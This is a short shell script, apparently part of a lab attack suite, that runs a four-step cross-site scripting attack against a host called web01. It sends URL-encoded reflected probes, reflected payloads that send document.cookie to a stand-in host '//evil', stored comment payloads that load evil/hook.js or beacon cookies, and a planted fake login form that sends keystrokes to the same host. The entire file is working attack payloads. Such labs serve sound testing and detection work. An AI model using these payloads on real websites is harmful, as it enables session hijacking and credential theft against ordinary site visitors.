#!/bin/sh
# Cross-site scripting against web01 (T1190): a reflected probe, then cookie theft, a stored
# payload, and a form that beacons back to the attacker.
STEP_TOTAL=4; . /lab/attacks/lib.sh
use_ip
step "Reflected probe to see if input comes back unescaped"
hit "/search.php?q=%3Cscript%3Ealert(1)%3C/script%3E"
hit "/search.php?q=%22%3E%3Csvg/onload=alert(1)%3E"
step "Reflected payload that steals the session cookie"
hit "/search.php?q=%3Cscript%3Edocument.location='//evil/c?'%2Bdocument.cookie%3C/script%3E"
hit "/search.php?q=%3Cimg%20src=x%20onerror=fetch('//evil/'%2Bdocument.cookie)%3E"
step "Storing a payload in a comment so it runs for other visitors"
hit "/comment.php?body=%3Cscript%20src=//evil/hook.js%3E%3C/script%3E"
hit "/comment.php?body=%3Csvg%20onload=fetch('//evil/'%2Bdocument.cookie)%3E"
step "Planting a fake login form that beacons keystrokes back"
hit "/comment.php?body=%3Cform%20action=//evil/log%3E%3Cinput%20name=pw%20onkeyup=fetch('//evil/k?'%2Bthis.value)%3E"
say "XSS complete: reflected, cookie-stealing and stored payloads sent"
done_attack "xss finished"
